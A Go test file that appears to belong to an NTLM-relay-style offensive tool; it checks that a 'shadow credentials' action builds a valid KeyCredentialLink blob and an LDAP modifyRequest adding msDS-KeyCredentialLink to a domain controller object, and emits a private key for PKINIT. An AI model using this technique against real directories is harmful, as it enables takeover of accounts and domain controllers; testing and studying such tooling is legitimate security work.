package relay

import (
	"crypto/rsa"
	"crypto/sha256"
	"crypto/x509"
	"encoding/binary"
	"encoding/pem"
	"math/big"
	"testing"
	"time"
)

// kclParse walks a KEYCREDENTIALLINK_BLOB into (version, ordered entries). It is
// the test-side inverse of buildKeyCredentialBlob, so the layout is verified by
// round-trip rather than a brittle hardcoded hex string.
func kclParse(t *testing.T, blob []byte) (uint32, [][2]interface{}) {
	t.Helper()
	if len(blob) < 4 {
		t.Fatalf("blob too short")
	}
	ver := binary.LittleEndian.Uint32(blob[:4])
	var entries [][2]interface{}
	b := blob[4:]
	for len(b) > 0 {
		if len(b) < 3 {
			t.Fatalf("truncated entry header")
		}
		l := int(binary.LittleEndian.Uint16(b[:2]))
		id := b[2]
		b = b[3:]
		if len(b) < l {
			t.Fatalf("truncated entry value")
		}
		entries = append(entries, [2]interface{}{id, append([]byte{}, b[:l]...)})
		b = b[l:]
	}
	return ver, entries
}

func TestKeyCredentialBlobLayout(t *testing.T) {
	// Deterministic small RSA key so the test is fast and stable.
	priv := &rsa.PrivateKey{PublicKey: rsa.PublicKey{N: new(big.Int).SetBytes(bytes256()), E: 65537}}
	var dev [16]byte
	for i := range dev {
		dev[i] = byte(i + 1)
	}
	created := time.Date(2024, 3, 4, 5, 6, 7, 0, time.UTC)

	blob := buildKeyCredentialBlob(&priv.PublicKey, dev, created)
	ver, entries := kclParse(t, blob)
	if ver != kclVersion2 {
		t.Fatalf("version = 0x%x, want 0x%x", ver, kclVersion2)
	}

	wantOrder := []byte{kclKeyID, kclKeyHash, kclKeyMaterial, kclKeyUsage, kclKeySource, kclDeviceID, kclCustomKeyInfo, kclLastLogonTime, kclKeyCreateTime}
	if len(entries) != len(wantOrder) {
		t.Fatalf("entry count = %d, want %d", len(entries), len(wantOrder))
	}
	got := map[byte][]byte{}
	for i, e := range entries {
		id := e[0].(byte)
		if id != wantOrder[i] {
			t.Fatalf("entry %d id = 0x%02x, want 0x%02x", i, id, wantOrder[i])
		}
		got[id] = e[1].([]byte)
	}

	// KeyMaterial must be a BCRYPT_RSAPUBLICKEY ("RSA1" magic).
	material := got[kclKeyMaterial]
	if string(material[:4]) != bcryptRSAPublic {
		t.Fatalf("KeyMaterial magic = %q, want RSA1", material[:4])
	}
	// KeyID = SHA256(KeyMaterial).
	kid := sha256.Sum256(material)
	if string(got[kclKeyID]) != string(kid[:]) {
		t.Fatalf("KeyID != SHA256(KeyMaterial)")
	}
	// KeyHash = SHA256(all entry bytes after the KeyHash entry).
	tail := blobTailAfterKeyHash(t, blob)
	kh := sha256.Sum256(tail)
	if string(got[kclKeyHash]) != string(kh[:]) {
		t.Fatalf("KeyHash != SHA256(tail)")
	}
	// KeyUsage NGC, KeySource AD, DeviceId preserved.
	if len(got[kclKeyUsage]) != 1 || got[kclKeyUsage][0] != kclKeyUsageNGC {
		t.Fatalf("KeyUsage != NGC")
	}
	if len(got[kclKeySource]) != 1 || got[kclKeySource][0] != kclKeySourceAD {
		t.Fatalf("KeySource != AD")
	}
	if string(got[kclDeviceID]) != string(dev[:]) {
		t.Fatalf("DeviceId not preserved")
	}
	// FILETIME round-trips to the creation time (within 100ns resolution).
	ft := binary.LittleEndian.Uint64(got[kclKeyCreateTime])
	gotNS := (int64(ft) - filetimeEpochDelta) * 100
	if gotNS != created.UnixNano() {
		t.Fatalf("FILETIME = %d ns, want %d ns", gotNS, created.UnixNano())
	}
}

// blobTailAfterKeyHash returns the serialized bytes of every entry following the
// KeyHash entry — the exact preimage of the KeyHash.
func blobTailAfterKeyHash(t *testing.T, blob []byte) []byte {
	t.Helper()
	b := blob[4:] // skip version
	// entry 0 = KeyID
	l := int(binary.LittleEndian.Uint16(b[:2]))
	b = b[3+l:]
	// entry 1 = KeyHash
	l = int(binary.LittleEndian.Uint16(b[:2]))
	b = b[3+l:]
	return b
}

func TestDNWithBinary(t *testing.T) {
	blob := []byte{0xAB, 0xCD}
	got := dnWithBinary(blob, "CN=DC01,OU=Domain Controllers,DC=corp,DC=local")
	want := "B:4:ABCD:CN=DC01,OU=Domain Controllers,DC=corp,DC=local"
	if got != want {
		t.Fatalf("dnWithBinary = %q, want %q", got, want)
	}
}

func TestNewShadowCredActionEmitsUsableMaterial(t *testing.T) {
	res, err := NewShadowCredAction("CN=DC01,DC=corp,DC=local")
	if err != nil {
		t.Fatalf("NewShadowCredAction: %v", err)
	}
	if res.Action.Name() != "shadowcred" {
		t.Fatalf("action name = %q", res.Action.Name())
	}
	// The emitted private key must parse (operator PKINIT input).
	blk, _ := pem.Decode([]byte(res.PrivateKeyPEM))
	if blk == nil {
		t.Fatalf("private key PEM did not decode")
	}
	if _, err := x509.ParsePKCS8PrivateKey(blk.Bytes); err != nil {
		t.Fatalf("private key not PKCS8: %v", err)
	}
	// The self-signed cert must parse.
	cblk, _ := pem.Decode([]byte(res.CertPEM))
	if cblk == nil {
		t.Fatalf("cert PEM did not decode")
	}
	if _, err := x509.ParseCertificate(cblk.Bytes); err != nil {
		t.Fatalf("cert did not parse: %v", err)
	}
	// The modifyRequest must be a well-formed LDAPMessage targeting the DN and
	// msDS-KeyCredentialLink with operation add(0).
	msg := res.Action.Build(7)
	assertShadowModify(t, msg, "CN=DC01,DC=corp,DC=local")
}

func assertShadowModify(t *testing.T, msg []byte, dn string) {
	t.Helper()
	tag, seq, rest, err := readTLV(msg)
	if err != nil || tag != 0x30 || len(rest) != 0 {
		t.Fatalf("outer SEQUENCE: tag=0x%02x err=%v", tag, err)
	}
	// messageID
	_, _, afterID, err := readTLV(seq)
	if err != nil {
		t.Fatalf("messageID: %v", err)
	}
	op, opContent, _, err := readTLV(afterID)
	if err != nil || op != tagModifyRequest {
		t.Fatalf("modifyRequest: op=0x%02x err=%v", op, err)
	}
	// object DN (first OCTET STRING)
	_, objDN, afterDN, err := readTLV(opContent)
	if err != nil {
		t.Fatalf("object DN: %v", err)
	}
	if string(objDN) != dn {
		t.Fatalf("object DN = %q, want %q", objDN, dn)
	}
	// changes SEQUENCE → one change SEQUENCE → operation ENUM add(0)
	_, changes, _, err := readTLV(afterDN)
	if err != nil {
		t.Fatalf("changes: %v", err)
	}
	_, change, _, err := readTLV(changes)
	if err != nil {
		t.Fatalf("change: %v", err)
	}
	otag, opv, _, err := readTLV(change)
	if err != nil || otag != 0x0A {
		t.Fatalf("operation ENUM: tag=0x%02x err=%v", otag, err)
	}
	if berDecodeInt(opv) != 0 {
		t.Fatalf("operation = %d, want 0 (add)", berDecodeInt(opv))
	}
}

// bytes256 is a fixed 256-byte modulus for the deterministic RSA key.
func bytes256() []byte {
	b := make([]byte, 256)
	b[0] = 0xC0 // ensure high bit / 2048-bit-ish
	for i := 1; i < len(b); i++ {
		b[i] = byte(i * 7)
	}
	return b
}
